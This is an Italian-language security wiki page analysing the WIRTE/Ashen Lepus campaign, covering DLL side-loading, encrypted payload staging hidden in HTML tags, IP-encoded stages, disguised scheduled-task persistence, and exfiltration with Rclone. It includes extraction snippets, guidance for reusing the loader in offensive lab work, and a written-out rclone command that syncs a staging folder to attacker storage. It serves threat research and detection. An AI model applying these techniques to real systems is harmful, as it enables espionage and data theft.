# <span class="translation-source-anchor" id="advanced-dll-side-loading-with-html-embedded-payload-staging"></span>Caricamento laterale avanzato di DLL con staging di payload incorporati in HTML

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tradecraft-overview"></span>Panoramica delle tecniche operative

Ashen Lepus (alias WIRTE) ha trasformato in arma uno schema ripetibile che concatena il caricamento laterale di DLL, payload HTML distribuiti per fasi e backdoor .NET modulari per mantenere la persistenza nelle reti diplomatiche del Medio Oriente. La tecnica è riutilizzabile da qualsiasi operatore perché si basa su:<sup>[[1]](#references)</sup>

- **Ingegneria sociale basata su archivi**: PDF innocui invitano i bersagli a scaricare un archivio RAR da un sito di condivisione file. L’archivio include un EXE di visualizzazione documenti dall’aspetto autentico, una DLL dannosa con il nome di una libreria attendibile (ad es. `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll`) e un PDF-esca `Document.pdf`.
- **Abuso dell’ordine di ricerca delle DLL**: la vittima fa doppio clic sull’EXE, Windows risolve l’importazione della DLL dalla directory corrente e il loader dannoso (AshenLoader) viene eseguito all’interno del processo attendibile, mentre il PDF-esca si apre per non destare sospetti.
- **Staging tramite strumenti già presenti nel sistema**: ogni fase successiva (AshenStager → AshenOrchestrator → moduli) rimane fuori dal disco fino al momento necessario e viene distribuita sotto forma di blob crittografati nascosti in risposte HTML altrimenti innocue.

## <span class="translation-source-anchor" id="multi-stage-side-loading-chain"></span>Catena di caricamento laterale a più fasi

1. **EXE-esca → AshenLoader**: l’EXE carica lateralmente AshenLoader, che esegue la ricognizione dell’host, lo crittografa con AES-CTR e lo invia tramite POST in parametri a rotazione come `token=`, `id=`, `q=` o `auth=` verso percorsi dall’aspetto di API (ad es. `/api/v2/account`).<sup>[[1]](#references)</sup>
2. **Estrazione dall’HTML**: il server C2 rivela la fase successiva solo quando la geolocalizzazione dell’indirizzo IP del client corrisponde alla regione bersaglio e `User-Agent` corrisponde all’impianto, ostacolando le sandbox. Se i controlli vengono superati, il corpo HTTP contiene un blob `<headerp>...</headerp>` con il payload AshenStager crittografato con Base64/AES-CTR.
3. **Secondo caricamento laterale**: AshenStager viene distribuito insieme a un altro binario legittimo che importa `wtsapi32.dll`. La copia dannosa iniettata nel binario recupera altro HTML, questa volta estraendo `<article>...</article>` per recuperare AshenOrchestrator.
4. **AshenOrchestrator**: controller .NET modulare che decodifica una configurazione JSON in Base64. I campi `tg` e `au` della configurazione vengono concatenati e sottoposti a hash per ottenere la chiave AES, che decrittografa `xrk`. I byte risultanti fungono da chiave XOR per ogni blob di moduli recuperato in seguito.
5. **Distribuzione dei moduli**: ogni modulo è descritto tramite commenti HTML che reindirizzano il parser a un tag arbitrario, eludendo le regole statiche che cercano solo `<headerp>` o `<article>`. I moduli includono la persistenza (`PR*`), i programmi di disinstallazione (`UN*`), la ricognizione (`SN`), l’acquisizione di schermate (`SCT`) e l’esplorazione di file (`FE`).

### <span class="translation-source-anchor" id="html-container-parsing-pattern"></span>Schema di analisi dei contenitori HTML

```csharp
var tag = Regex.Match(html, "<!--\s*TAG:\s*<(.*?)>\s*-->").Groups[1].Value;
var base64 = Regex.Match(html, $"<{tag}>(.*?)</{tag}>", RegexOptions.Singleline).Groups[1].Value;
var aesBytes = AesCtrDecrypt(Convert.FromBase64String(base64), key, nonce);
var module = XorBytes(aesBytes, xorKey);
LoadModule(JsonDocument.Parse(Encoding.UTF8.GetString(module)));
```

Anche se i difensori bloccano o rimuovono un elemento specifico, all’operatore basta modificare il tag indicato nel commento HTML per riprendere la distribuzione.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-extraction-helper-python"></span>Helper di estrazione rapida (Python)

```python
import base64, re, requests

html = requests.get(url, headers={"User-Agent": ua}).text
tag = re.search(r"<!--\s*TAG:\s*<(.*?)>\s*-->", html, re.I).group(1)
b64 = re.search(fr"<{tag}>(.*?)</{tag}>", html, re.S | re.I).group(1)
blob = base64.b64decode(b64)
# decrypt blob with AES-CTR, then XOR if required
```

## <span class="translation-source-anchor" id="html-staging-evasion-parallels"></span>Analogie con l’elusione tramite staging HTML

Le ricerche recenti di Talos sullo smuggling HTML evidenziano payload nascosti come stringhe Base64 all’interno di blocchi `<script>` negli allegati HTML e decodificati a runtime tramite JavaScript.<sup>[[2]](#references)</sup> Lo stesso trucco può essere riutilizzato nelle risposte C2: inserire blob crittografati in un tag script (o in un altro elemento DOM) e decodificarli in memoria prima di AES/XOR, facendo apparire la pagina come normale HTML. Talos mostra anche offuscamento a più livelli (rinomina degli identificatori e Base64/Caesar/AES) all’interno dei tag script, facilmente applicabile ai blob C2 distribuiti tramite HTML.<sup>[[2]](#references)</sup> È pertinente anche un successivo articolo di Talos sulla **salatura del testo nascosto** : suddividere Base64 con commenti HTML irrilevanti o spazi bianchi basta a eludere i semplici estrattori basati su regex, mantenendo al contempo banale la ricostruzione lato browser.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="recent-variant-notes-2024-2025"></span>Note sulle varianti recenti (2024-2025)

- Check Point ha osservato campagne WIRTE nel 2024 che si basavano ancora sul caricamento laterale tramite archivi, ma utilizzavano `propsys.dll` (stagerx64) come prima fase. Lo stager decodifica il payload successivo con Base64 + XOR (chiave `53`), invia richieste HTTP con un `User-Agent` hardcoded ed estrae blob crittografati incorporati tra tag HTML. In un ramo, lo stage è stato ricostruito da un lungo elenco di stringhe IP incorporate, decodificate tramite `RtlIpv4StringToAddressA` e poi concatenate nei byte del payload.<sup>[[3]](#references)</sup>
- OWN-CERT ha documentato strumenti WIRTE precedenti in cui il dropper sideloaded `wtsapi32.dll` proteggeva le stringhe con Base64 + TEA e usava il nome stesso della DLL come chiave di decrittazione; poi offuscava con XOR/Base64 i dati di identificazione dell’host prima di inviarli al C2.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="reconstructing-ip-encoded-stages"></span>Ricostruire gli stage codificati negli IP

Il ramo `propsys.dll` di WIRTE del 2024 dimostra che il PE successivo non deve necessariamente risiedere in un unico blocco HTML contiguo. Il loader può memorizzare i byte dello stage in stringhe separate da punti, nel formato IPv4, e ricostruirli con `RtlIpv4StringToAddressA`, uno schema strettamente correlato alle tecniche di **IPfuscation** di Hive.<sup>[[3]](#references)[[5]](#references)</sup> Dal punto di vista operativo, è utile quando l’autore della minaccia vuole che la pagina HTML contenga ciò che sembra costituito da IOC innocui o dati di configurazione, invece di un payload Base64 evidente.

```python
import pathlib, re, socket

text = pathlib.Path("stage.txt").read_text(encoding="utf-8")
ips = re.findall(r'((?:\d{1,3}\.){3}\d{1,3})', text)
blob = b"".join(socket.inet_aton(ip) for ip in ips)
pathlib.Path("stage.bin").write_bytes(blob)
```

Se i byte recuperati iniziano con `MZ`, probabilmente hai ricostruito direttamente il PE successivo. In caso contrario, verifica la presenza di un livello iniziale XOR/Base64 o di piccoli blocchi delimitatori tra gli indirizzi.

## <span class="translation-source-anchor" id="swappable-dll-names--host-rotation"></span>Nomi di DLL sostituibili e rotazione degli host

Una caratteristica importante di questo schema è che il **backend di staging HTML/AES/XOR può rimanere invariato mentre cambia soltanto la coppia usata per il sideload**. Nel corso delle campagne, WIRTE ha alternato `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll` e `propsys.dll`; questo è utile perché:<sup>[[1]](#references)[[3]](#references)</sup>

- `propsys.dll` e `wtsapi32.dll` sono nomi di DLL Windows poco appariscenti, che i difensori si aspettano di trovare in `%System32%` / `%SysWOW64%`.
- I cataloghi pubblici come **HijackLibs** associano già molti binari che caricano quei nomi di DLL da una directory dell’applicazione copiata, offrendo agli operatori host sostitutivi senza dover riprogettare lo stager.
- È necessario adattare per ciascun host soltanto l’insieme delle funzioni esportate. Di norma, il parser HTML, le routine AES/XOR e il loader dei moduli possono essere trasferiti senza modifiche in una DLL proxy di inoltro.

Per il lavoro offensivo in laboratorio, questo significa poter suddividere il problema in **(1) trovare un host stabile e firmato che risolva localmente il nome della DLL scelto** e **(2) riutilizzare dietro quella DLL la stessa logica di caricamento dello staging HTML**.

## <span class="translation-source-anchor" id="crypto--c2-hardening"></span>Rafforzamento della crittografia e del C2

- **AES-CTR ovunque**: i loader attuali incorporano chiavi a 256 bit e nonce (ad es. `{9a 20 51 98 ...}`) e, facoltativamente, aggiungono un livello XOR usando stringhe come `msasn1.dll` prima o dopo la decrittazione.<sup>[[1]](#references)</sup>
- **Varianti del materiale delle chiavi**: i loader precedenti usavano Base64 + TEA per proteggere le stringhe incorporate, derivando la chiave di decrittazione dal nome della DLL malevola (ad es. `wtsapi32.dll`).<sup>[[4]](#references)</sup>
- **Separazione dell’infrastruttura e mimetizzazione dei sottodomini**: i server di staging sono separati per strumento, ospitati su ASN diversi e talvolta presentati tramite sottodomini dall’aspetto legittimo, così la compromissione di uno stage non espone gli altri.
- **Esfiltrazione mascherata della ricognizione**: i dati enumerati ora includono gli elenchi di Program Files per individuare applicazioni di alto valore e vengono sempre crittografati prima di lasciare l’host.
- **Rotazione degli URI**: i parametri di query e i percorsi REST cambiano tra una campagna e l’altra (`/api/v1/account?token=` → `/api/v2/account?auth=`), invalidando i rilevamenti fragili.
- **Vincolo dello User-Agent e reindirizzamenti sicuri**: l’infrastruttura C2 risponde soltanto a stringhe UA esatte e, in caso contrario, reindirizza a siti innocui di notizie o salute per confondersi con il traffico legittimo.
- **Distribuzione condizionata**: i server applicano restrizioni geografiche e rispondono soltanto agli impianti autentici. I client non autorizzati ricevono HTML innocuo.

## <span class="translation-source-anchor" id="persistence--execution-loop"></span>Ciclo di persistenza ed esecuzione

AshenStager crea attività pianificate che si spacciano per operazioni di manutenzione di Windows e vengono eseguite tramite `svchost.exe`, ad es.:<sup>[[1]](#references)</sup>

- `C:\Windows\System32\Tasks\Windows\WindowsDefenderUpdate\Windows Defender Updater`
- `C:\Windows\System32\Tasks\Windows\WindowsServicesUpdate\Windows Services Updater`
- `C:\Windows\System32\Tasks\Automatic Windows Update`

Queste attività riavviano la catena di sideloading all’avvio o a intervalli regolari, consentendo ad AshenOrchestrator di richiedere nuovi moduli senza dover accedere nuovamente al disco.

## <span class="translation-source-anchor" id="using-benign-sync-clients-for-exfiltration"></span>Uso di client di sincronizzazione legittimi per l’esfiltrazione

Gli operatori collocano i documenti diplomatici in `C:\Users\Public` (leggibile da tutti e non sospetto) tramite un modulo dedicato, quindi scaricano il binario legittimo [Rclone](https://rclone.org/) per sincronizzare quella directory con uno spazio di archiviazione controllato dagli aggressori. Unit42 segnala che questa è la prima volta che l’attore è stato osservato mentre utilizzava Rclone per l’esfiltrazione, in linea con la tendenza più ampia ad abusare di strumenti di sincronizzazione legittimi per confondersi con il traffico normale:<sup>[[1]](#references)</sup>

1. **Preparazione**: copiare/raccogliere i file bersaglio in `C:\Users\Public\{campaign}\`.
2. **Configurazione**: distribuire una configurazione di Rclone che punti a un endpoint HTTPS controllato dagli aggressori (ad es. `api.technology-system[.]com`).
3. **Sincronizzazione**: eseguire `rclone sync "C:\Users\Public\campaign" remote:ingest --transfers 4 --bwlimit 4M --quiet` in modo che il traffico sembri quello dei normali backup sul cloud.

Poiché Rclone è ampiamente usato per flussi di lavoro di backup legittimi, i difensori devono concentrarsi sulle esecuzioni anomale (nuovi binari, destinazioni remote insolite o sincronizzazioni improvvise di `C:\Users\Public`).

## <span class="translation-source-anchor" id="detection-pivots"></span>Punti di rilevamento

- Generare un avviso per i **processi firmati** che caricano inaspettatamente DLL da percorsi scrivibili dagli utenti (filtri di Procmon + `Get-ProcessMitigation -Module`), soprattutto quando i nomi delle DLL includono `netutils`, `srvcli`, `dwampi`, `wtsapi32` o `propsys`.<sup>[[6]](#references)</sup>
- Esaminare le risposte HTTPS sospette alla ricerca di **grandi blocchi Base64 incorporati in tag insoliti** o nascosti nei commenti `<!-- TAG: <xyz> -->`.
- Normalizzare prima l’HTML: **rimuovere i commenti e comprimere gli spazi prima di estrarre Base64**, poiché le tecniche evasive di tipo hidden-text-salting possono suddividere i payload tra i confini dei commenti.
- Estendere la ricerca nell’HTML alle **stringhe Base64 all’interno dei blocchi `<script>`** (una fase di staging simile all’HTML smuggling), decodificate tramite JavaScript prima dell’elaborazione AES/XOR.
- Cercare chiamate ripetute a **`RtlIpv4StringToAddressA` seguite dall’assemblaggio di buffer**, soprattutto quando le stringhe circostanti sono lunghi elenchi di indirizzi IPv4 anziché veri obiettivi di rete.
- Cercare **attività pianificate** che eseguono `svchost.exe` con argomenti non relativi ai servizi o rimandano alle directory del dropper.
- Monitorare i **reindirizzamenti C2** che restituiscono payload solo per stringhe `User-Agent` esatte e che altrimenti reindirizzano a domini legittimi di notizie/salute.
- Monitorare la presenza di **binari Rclone** al di fuori delle posizioni gestite dall’IT, di nuovi file `rclone.conf` o di processi di sincronizzazione che prelevano dati da directory di staging come `C:\Users\Public`.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Ashen Lepus, affiliato ad Hamas, prende di mira entità diplomatiche in Medio Oriente con la nuova suite di malware AshTag](https://unit42.paloaltonetworks.com/hamas-affiliate-ashen-lepus-uses-new-malware-suite-ashtag/)
- [2] [Nascosto tra i tag: approfondimenti sulle tecniche evasive nell’HTML smuggling](https://blog.talosintelligence.com/hidden-between-the-tags-insights-into-evasion-techniques-in-html-smuggling/)
- [3] [L’attore di minacce WIRTE, affiliato ad Hamas, prosegue le operazioni in Medio Oriente e passa ad attività dirompenti](https://research.checkpoint.com/2024/hamas-affiliated-threat-actor-expands-to-disruptive-activity/)
- [4] [WIRTE: alla ricerca del tempo perduto](https://www.own.security/en/ressources/blog/wirte-analyse-campagne-cyber-own-cert)
- [5] [Il ransomware Hive distribuisce una nuova tecnica di IPfuscation per eludere il rilevamento](https://www.sentinelone.com/blog/hive-ransomware-deploys-novel-ipfuscation-technique/)
- [6] [Possibile sideloading di DLL di sistema da percorsi non di sistema](https://detection.fyi/sigmahq/sigma/windows/image_load/image_load_side_load_from_non_system_location/)
- [7] [Condire le minacce via e-mail con il text salting nascosto](https://blog.talosintelligence.com/seasoning-email-threats-with-hidden-text-salting/)

{{#include ../../../banners/hacktricks-training.md}}
